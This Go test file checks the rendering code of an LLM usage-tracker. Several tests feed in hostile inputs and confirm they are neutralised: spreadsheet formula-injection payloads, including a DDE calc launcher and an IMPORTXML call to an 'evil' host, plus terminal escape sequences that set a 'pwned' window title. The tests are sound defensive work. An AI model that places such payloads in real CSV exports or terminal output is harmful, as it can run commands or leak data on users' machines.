package usage

import (
	"bytes"
	"encoding/csv"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/jdziat/llm-usage-tracker/pkg/core"
)

func sampleRows() []core.Row {
	return []core.Row{{
		Key:          "2026-05-18",
		Source:       "codex",
		SessionID:    "s1",
		Project:      "/work/repo",
		Start:        time.Date(2026, 5, 18, 10, 0, 0, 0, time.UTC),
		LastActivity: time.Date(2026, 5, 18, 10, 5, 0, 0, time.UTC),
		ModelsUsed:   []string{"gpt-5.5"},
		Tokens: core.Tokens{
			Input:     10,
			Output:    3,
			CacheRead: 20,
			CostUSD:   0.001,
		},
	}}
}

func TestWriteCSVReport(t *testing.T) {
	var buf bytes.Buffer
	if err := writeCSV(&buf, RenderOptions{}, sampleRows()); err != nil {
		t.Fatal(err)
	}
	out := buf.String()
	if !strings.Contains(out, "key,source,session_id") {
		t.Fatalf("missing CSV header: %s", out)
	}
	if !strings.Contains(out, "2026-05-18,codex,s1,/work/repo") {
		t.Fatalf("missing CSV row: %s", out)
	}
}

func TestWriteHTMLReport(t *testing.T) {
	var buf bytes.Buffer
	err := writeHTML(&buf, "Usage <Report>", core.Query{View: "daily"}, RenderOptions{}, core.Result{
		View:     "daily",
		Rows:     sampleRows(),
		Totals:   core.Tokens{Input: 10, Output: 3, CacheRead: 20, CostUSD: 0.001},
		Warnings: []core.Warning{{Message: "warning <x>"}},
	})
	if err != nil {
		t.Fatal(err)
	}
	out := buf.String()
	if !strings.Contains(out, "<!doctype html>") || !strings.Contains(out, "Usage &lt;Report&gt;") {
		t.Fatalf("missing escaped HTML title: %s", out)
	}
	if !strings.Contains(out, "warning &lt;x&gt;") {
		t.Fatalf("missing escaped warning: %s", out)
	}
}

func TestFieldsSelectionAndOrdering(t *testing.T) {
	fields, err := parseFields("models,cost,total")
	if err != nil {
		t.Fatal(err)
	}
	var buf bytes.Buffer
	if err := writeCSV(&buf, RenderOptions{Fields: fields}, sampleRows()); err != nil {
		t.Fatal(err)
	}
	want := "models,cost_usd,total_tokens\ngpt-5.5,0.001000,33\n"
	if got := buf.String(); got != want {
		t.Fatalf("selected CSV fields mismatch\ngot:\n%s\nwant:\n%s", got, want)
	}

	buf.Reset()
	if err := Render(&buf, core.Result{Rows: sampleRows(), Totals: core.Tokens{Input: 10, Output: 3, CacheRead: 20, CostUSD: 0.001}}, core.Query{View: "daily"}, RenderOptions{Fields: fields}); err != nil {
		t.Fatal(err)
	}
	out := buf.String()
	modelIdx := strings.Index(out, "Models")
	costIdx := strings.Index(out, "Cost")
	totalIdx := strings.Index(out, "Total")
	if modelIdx < 0 || costIdx < 0 || totalIdx < 0 || modelIdx >= costIdx || costIdx >= totalIdx {
		t.Fatalf("table did not honor selected field order:\n%s", out)
	}
}

func TestWriteCSVNeutralizesFormulaInjection(t *testing.T) {
	ts := time.Date(2026, 5, 18, 10, 0, 0, 0, time.UTC)
	rows := []core.Row{
		{
			Key:          "=CMD|'/C calc'!A0",
			Source:       "+claude",
			SessionID:    "-sess",
			Project:      "@SUM(A1:A2)",
			Start:        ts,
			LastActivity: ts.Add(5 * time.Minute),
			ModelsUsed:   []string{"\t=1+1"},
			Tokens:       core.Tokens{Input: 10, Output: 5, CostUSD: 0.25},
			ModelBreakdowns: []core.ModelBreakdown{
				{Model: "=IMPORTXML(\"http://evil\", \"//a\")", Tokens: core.Tokens{Input: 10, Output: 5, CostUSD: 0.25}},
			},
		},
		{
			Key:        "\r=2+2",
			Source:     "  +codex",
			SessionID:  "safe-sess",
			Project:    "/work/normal",
			ModelsUsed: []string{"gpt-5.5"},
			Tokens:     core.Tokens{Input: 20, Output: 10, CostUSD: 0.50},
		},
	}

	t.Run("default CSV and breakdowns", func(t *testing.T) {
		var buf bytes.Buffer
		if err := writeCSV(&buf, RenderOptions{Breakdown: true}, rows); err != nil {
			t.Fatal(err)
		}
		records, err := csv.NewReader(&buf).ReadAll()
		if err != nil {
			t.Fatalf("invalid CSV output: %v\n%s", err, buf.String())
		}
		if len(records) != 4 {
			t.Fatalf("record count = %d, want 4 (header + 2 rows + 1 breakdown)", len(records))
		}
		// Row 1: all formula string fields prefixed, dates and numbers untouched.
		r1 := records[1]
		if r1[0] != "'=CMD|'/C calc'!A0" {
			t.Errorf("row1 key = %q", r1[0])
		}
		if r1[1] != "'+claude" {
			t.Errorf("row1 source = %q", r1[1])
		}
		if r1[2] != "'-sess" {
			t.Errorf("row1 session_id = %q", r1[2])
		}
		if r1[3] != "'@SUM(A1:A2)" {
			t.Errorf("row1 project = %q", r1[3])
		}
		if r1[4] != "2026-05-18T10:00:00Z" {
			t.Errorf("row1 start modified: %q", r1[4])
		}
		if r1[6] != "10" || r1[12] != "0.250000" {
			t.Errorf("row1 numeric columns modified: input=%q cost=%q", r1[6], r1[12])
		}
		if r1[14] != "'\t=1+1" {
			t.Errorf("row1 models = %q", r1[14])
		}

		// Breakdown row: indented formula key prefixed.
		rb := records[2]
		if rb[0] != "'  =IMPORTXML(\"http://evil\", \"//a\")" {
			t.Errorf("breakdown key = %q", rb[0])
		}
		if rb[14] != "'=IMPORTXML(\"http://evil\", \"//a\")" {
			t.Errorf("breakdown models = %q", rb[14])
		}

		// Row 2: leading CR and leading whitespace before '+' neutralized; safe strings unchanged.
		r2 := records[3]
		if r2[0] != "'\r=2+2" {
			t.Errorf("row2 key = %q", r2[0])
		}
		if r2[1] != "'  +codex" {
			t.Errorf("row2 source = %q", r2[1])
		}
		if r2[2] != "safe-sess" || r2[3] != "/work/normal" || r2[14] != "gpt-5.5" {
			t.Errorf("safe cells unexpectedly altered: %q %q %q", r2[2], r2[3], r2[14])
		}
	})

	t.Run("fields CSV and breakdowns", func(t *testing.T) {
		fields, err := parseFields("key,source,session_id,project,models,input,cost")
		if err != nil {
			t.Fatal(err)
		}
		var buf bytes.Buffer
		if err := writeCSV(&buf, RenderOptions{Fields: fields, Breakdown: true}, rows[:1]); err != nil {
			t.Fatal(err)
		}
		records, err := csv.NewReader(&buf).ReadAll()
		if err != nil {
			t.Fatalf("invalid CSV output: %v\n%s", err, buf.String())
		}
		if len(records) != 3 {
			t.Fatalf("record count = %d, want 3", len(records))
		}
		r1 := records[1]
		if r1[0] != "'=CMD|'/C calc'!A0" || r1[1] != "'+claude" || r1[2] != "'-sess" || r1[3] != "'@SUM(A1:A2)" || r1[4] != "'\t=1+1" {
			t.Errorf("fields row1 not sanitized: %#v", r1)
		}
		if r1[5] != "10" || r1[6] != "0.250000" {
			t.Errorf("fields numeric cells altered: %#v", r1[5:7])
		}
		rb := records[2]
		if rb[0] != "'  =IMPORTXML(\"http://evil\", \"//a\")" || rb[4] != "'=IMPORTXML(\"http://evil\", \"//a\")" {
			t.Errorf("fields breakdown row not sanitized: %#v", rb)
		}
	})
}

func TestRenderTableStripsTerminalEscapes(t *testing.T) {
	longUTF8 := strings.Repeat("日本語🚀", 12)
	rows := []core.Row{{
		Key:        "\x1b[31mred-key\x1b[0m\x1b]0;pwned\x07",
		Project:    "\xc2\x9b31mproj\r\ninject",
		ModelsUsed: []string{"\x1b[32mmodel-a\x1b[0m", longUTF8},
		Tokens:     core.Tokens{Input: 100, Output: 50, CostUSD: 1.5},
		ModelBreakdowns: []core.ModelBreakdown{
			{Model: "\x1b[1m" + longUTF8 + "\x1b[0m", Tokens: core.Tokens{Input: 100, Output: 50, CostUSD: 1.5}},
		},
	}}
	res := core.Result{View: "summary", Rows: rows, Totals: rows[0].Tokens}
	q := core.Query{View: "summary"}

	for _, format := range []string{"", "pretty"} {
		t.Run("format="+format, func(t *testing.T) {
			var buf bytes.Buffer
			opts := RenderOptions{Format: format, Breakdown: true, Fields: []string{"key", "project", "models", "cost"}}
			if err := Render(&buf, res, q, opts); err != nil {
				t.Fatal(err)
			}
			out := buf.String()
			if !utf8.ValidString(out) {
				t.Fatalf("rendered table contains invalid UTF-8:\n%q", out)
			}
			for _, forbidden := range []string{"\x1b", "\x07", "\r", "\xc2\x9b", "pwned"} {
				if strings.Contains(out, forbidden) {
					t.Errorf("rendered table leaked forbidden sequence %q:\n%q", forbidden, out)
				}
			}
			if !strings.Contains(out, "red-key") || !strings.Contains(out, "model-a") {
				t.Errorf("rendered table lost safe text:\n%s", out)
			}
		})
	}
}

func TestFormatDuration(t *testing.T) {
	cases := []struct {
		d    time.Duration
		want string
	}{
		{d: -5 * time.Minute, want: "0m"},
		{d: 0, want: "0m"},
		{d: 10 * time.Second, want: "0m"},
		{d: 29 * time.Second, want: "0m"},
		{d: 30 * time.Second, want: "1m"},
		{d: 5 * time.Minute, want: "5m"},
		{d: 1 * time.Hour, want: "1h"},
		{d: 1*time.Hour + 30*time.Minute, want: "1h30m"},
		{d: 8*time.Hour + 30*time.Minute, want: "8h30m"},
	}
	for _, tc := range cases {
		if got := formatDuration(tc.d); got != tc.want {
			t.Errorf("formatDuration(%v) = %q, want %q", tc.d, got, tc.want)
		}
	}
}
